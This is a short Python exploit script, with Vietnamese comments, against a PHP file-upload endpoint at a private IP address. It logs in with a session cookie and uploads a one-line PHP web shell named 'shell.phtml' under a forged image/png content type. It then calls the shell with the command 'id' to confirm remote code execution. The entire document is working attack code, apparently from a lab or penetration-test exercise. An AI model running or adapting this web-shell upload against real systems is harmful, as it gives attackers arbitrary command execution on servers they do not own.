import requests

url = "http://172.20.10.7/admin/upload.php"
cookies = {"PHPSESSID": "c89979da0e8086cac8d46e085a5c3b17"}

payload = '<?php system($_GET["cmd"]); ?>'
files = {
    "file": ("shell.phtml", payload, "image/png")  # giả mạo Content-Type ngay trong code
}

r = requests.post(url, cookies=cookies, files=files)
print(r.text)

# Kiểm chứng RCE
r2 = requests.get("http://172.20.10.7/uploads/shell.phtml", params={"cmd": "id"}, cookies=cookies)
print(r2.text)
